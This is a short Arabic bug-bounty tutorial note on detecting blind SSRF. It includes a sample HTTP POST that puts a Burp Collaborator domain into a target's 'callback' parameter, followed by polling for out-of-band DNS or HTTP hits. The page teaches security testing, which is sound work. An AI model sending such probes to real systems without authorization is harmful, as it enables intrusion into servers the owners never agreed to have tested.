> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/01-ssrf/README|📁 01-ssrf]]

---

# 👁️ كشف واستغلال الـ Blind SSRF (Out-of-Band SSRF)

> **المرحلة**: 07.1 | **الخطورة**: Medium / High | **متوسط المكافأة**: $1,000 - $5,000

---

## ⚡ كيفية الاكتشاف
في كثير من الأحيان، يقوم السيرفر بطلب الرابط لكنه لا يعرض محتواه لك في الاستجابة (Blind).
1. افتح **Burp Collaborator Client** واضغط **Copy to clipboard** للحصول على نطاق فريد:
`xyz.oastify.com`
2. ضع الرابط في المعامل المستهدف:
```http
POST /api/webhook/test HTTP/1.1
Host: target.com

{"callback": "http://xyz.oastify.com"}
```
3. في Burp Collaborator، اضغط **Poll now**.
4. إذا استلمت اتصال DNS أو HTTP قادم من عنوان IP سيرفر الهدف، فقد أثبتت وجود **Blind SSRF**!
